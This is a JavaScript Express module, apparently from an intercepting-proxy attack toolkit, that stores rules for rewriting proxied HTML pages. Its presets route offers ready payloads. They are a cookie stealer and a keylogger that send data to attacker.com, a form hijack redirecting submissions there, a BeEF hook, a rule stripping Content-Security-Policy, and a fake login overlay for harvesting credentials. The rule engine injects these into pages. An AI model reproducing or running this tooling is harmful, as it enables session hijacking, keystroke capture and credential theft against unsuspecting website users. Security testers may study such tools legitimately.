const express = require('express');
const { createModuleLogger } = require('./logger');

const logger = createModuleLogger('dom-manipulator');

class DomManipulator {
    constructor(options = {}) {
        this.db = options.db || null;
        this.io = options.io || null;
        this.initTable();
    }

    async initTable() {
        try {
            await this.db.db.query(`
                CREATE TABLE IF NOT EXISTS dom_rules (
                  id SERIAL PRIMARY KEY,
                  name VARCHAR(255) NOT NULL,
                  description TEXT,
                  rule_type VARCHAR(50) NOT NULL,
                  target_url_pattern VARCHAR(500),
                  css_selector VARCHAR(500),
                  action VARCHAR(50) NOT NULL,
                  payload TEXT,
                  position VARCHAR(50) DEFAULT 'append',
                  enabled BOOLEAN DEFAULT true,
                  session_id VARCHAR(255),
                  created_at TIMESTAMPTZ DEFAULT NOW()
                );
            `);
        } catch (error) {
            logger.error('Failed to create dom_rules table', error);
        }
    }

    getRouter() {
        const router = express.Router();

        router.get('/rules', async (req, res) => {
            try {
                const result = await this.db.db.query('SELECT * FROM dom_rules ORDER BY created_at DESC');
                res.json({ success: true, rules: result.rows });
            } catch (error) {
                res.status(500).json({ error: 'Internal server error' });
            }
        });

        router.post('/rules', async (req, res) => {
            try {
                const { name, description, rule_type, target_url_pattern, css_selector, action, payload, position, session_id } = req.body;
                if (!name || !rule_type || !action) return res.status(400).json({ error: 'Missing required fields' });

                const result = await this.db.db.query(
                    `INSERT INTO dom_rules 
                    (name, description, rule_type, target_url_pattern, css_selector, action, payload, position, session_id)
                    VALUES ($1, $2, $3, $4, $5, $6, $7, $8, $9)
                    RETURNING *`,
                    [name, description, rule_type, target_url_pattern, css_selector, action, payload, position, session_id || req.activeSessionId]
                );
                res.json({ success: true, rule: result.rows[0] });
            } catch (error) {
                res.status(500).json({ error: 'Internal server error' });
            }
        });

        router.put('/rules/:id', async (req, res) => {
            try {
                const { id } = req.params;
                const updates = req.body;
                // Simple dynamic update
                const keys = Object.keys(updates).filter(k => ['name', 'description', 'rule_type', 'target_url_pattern', 'css_selector', 'action', 'payload', 'position', 'enabled'].includes(k));
                if (keys.length === 0) return res.status(400).json({ error: 'No valid fields to update' });

                const setClause = keys.map((k, i) => `${k} = $${i + 2}`).join(', ');
                const values = keys.map(k => updates[k]);

                const result = await this.db.db.query(
                    `UPDATE dom_rules SET ${setClause} WHERE id = $1 RETURNING *`,
                    [id, ...values]
                );
                
                if (result.rows.length === 0) return res.status(404).json({ error: 'Rule not found' });
                res.json({ success: true, rule: result.rows[0] });
            } catch (error) {
                res.status(500).json({ error: 'Internal server error' });
            }
        });

        router.delete('/rules/:id', async (req, res) => {
            try {
                await this.db.db.query('DELETE FROM dom_rules WHERE id = $1', [req.params.id]);
                res.json({ success: true });
            } catch (error) {
                res.status(500).json({ error: 'Internal server error' });
            }
        });

        router.post('/rules/:id/toggle', async (req, res) => {
            try {
                const result = await this.db.db.query(
                    'UPDATE dom_rules SET enabled = NOT enabled WHERE id = $1 RETURNING enabled',
                    [req.params.id]
                );
                if (result.rows.length === 0) return res.status(404).json({ error: 'Rule not found' });
                res.json({ success: true, enabled: result.rows[0].enabled });
            } catch (error) {
                res.status(500).json({ error: 'Internal server error' });
            }
        });

        router.post('/apply', async (req, res) => {
            try {
                const { html, url } = req.body;
                if (!html) return res.status(400).json({ error: 'HTML is required' });

                const result = await this.applyRules(html, url);
                res.json({ success: true, html: result.html, modifications: result.modifications });
            } catch (error) {
                logger.error('Apply rules failed', error);
                res.status(500).json({ error: 'Internal server error' });
            }
        });

        router.post('/preview', async (req, res) => {
            try {
                const { html, rule_id } = req.body;
                const ruleResult = await this.db.db.query('SELECT * FROM dom_rules WHERE id = $1', [rule_id]);
                if (ruleResult.rows.length === 0) return res.status(404).json({ error: 'Rule not found' });

                const rule = ruleResult.rows[0];
                const result = this.executeRule(html, rule);
                res.json({ success: true, original: html, modified: result.html });
            } catch (error) {
                res.status(500).json({ error: 'Internal server error' });
            }
        });

        router.get('/presets', (req, res) => {
            const presets = [
                { name: "XSS Test Injection", rule_type: "inject_script", action: "inject", payload: "alert(1)", position: "body", description: "Injects simple alert(1)" },
                { name: "Form Hijack", rule_type: "modify_form", action: "replace_action", payload: "http://attacker.com/log", description: "Redirects all forms to attacker" },
                { name: "Cookie Stealer", rule_type: "inject_script", action: "inject", payload: "new Image().src='http://attacker.com/?c='+document.cookie", position: "body", description: "Exfiltrates cookies via image" },
                { name: "CSP Bypass", rule_type: "strip_header", action: "remove", payload: "Content-Security-Policy", description: "Removes CSP header" },
                { name: "Keylogger", rule_type: "inject_script", action: "inject", payload: "document.onkeypress = function(e) { new Image().src='http://attacker.com/k?k='+e.key; }", position: "body", description: "Simple keylogger" },
                { name: "BeEF Hook", rule_type: "inject_script", action: "inject", payload: "http://beef:3000/hook.js", position: "head", description: "Injects BeEF hook" },
                { name: "Credential Harvester", rule_type: "inject_script", action: "inject", payload: "document.body.innerHTML += '<div style=\"position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(0,0,0,0.8);z-index:9999\"><iframe src=\"http://attacker.com/login\" style=\"width:400px;height:300px;margin:10% auto;display:block\"></iframe></div>'", position: "body", description: "Fake login overlay" }
            ];
            res.json({ success: true, presets });
        });

        return router;
    }

    async applyRules(html, url) {
        // Fetch enabled rules
        const rulesResult = await this.db.db.query('SELECT * FROM dom_rules WHERE enabled = true');
        const rules = rulesResult.rows;

        let currentHtml = html;
        const modifications = [];

        for (const rule of rules) {
            if (rule.target_url_pattern && url && !url.includes(rule.target_url_pattern) && !url.match(new RegExp(rule.target_url_pattern))) {
                continue;
            }

            const result = this.executeRule(currentHtml, rule);
            if (result.modified) {
                currentHtml = result.html;
                modifications.push({ rule: rule.name, type: rule.rule_type });
            }
        }

        return { html: currentHtml, modifications };
    }

    executeRule(html, rule) {
        let modifiedHtml = html;
        let modified = false;

        switch (rule.rule_type) {
            case 'inject_script': {
                const scriptTag = rule.payload.startsWith('<script') ? rule.payload : `<script>${rule.payload}</script>`;
                if (rule.position === 'head') {
                    modifiedHtml = html.replace('</head>', `${scriptTag}</head>`);
                } else if (rule.position === 'start') {
                    modifiedHtml = html.replace(/<body([^>]*)>/i, `<body$1>${scriptTag}`);
                } else {
                    modifiedHtml = html.replace('</body>', `${scriptTag}</body>`);
                }
                modified = html !== modifiedHtml;
                break; }

            case 'modify_form':
                if (rule.action === 'replace_action') {
                    modifiedHtml = html.replace(/<form([^>]*)action=["']([^"']*)["']([^>]*)>/gi, (match, p1, p2, p3) => {
                        return `<form${p1}action="${rule.payload}"${p3}>`;
                    });
                    modified = html !== modifiedHtml;
                }
                break;

            case 'replace_element':
                // Very basic regex replacement for ID or class if selector is simple
                if (rule.css_selector.startsWith('#')) {
                    const id = rule.css_selector.substring(1);
                    const regex = new RegExp(`<([^>]+)id=["']${id}["']([^>]*)>([\\s\\S]*?)</\\1>`, 'gi');
                    modifiedHtml = html.replace(regex, rule.payload);
                    modified = html !== modifiedHtml;
                }
                break;
            
            case 'inject_css': {
                 const styleTag = `<style>${rule.payload}</style>`;
                 modifiedHtml = html.replace('</head>', `${styleTag}</head>`);
                 modified = html !== modifiedHtml;
                 break; }

            // Header rules are handled by proxy, but if passed here we ignore or handle if we could return headers
            // For now, only body mods
        }

        return { html: modifiedHtml, modified };
    }
}

module.exports = DomManipulator;
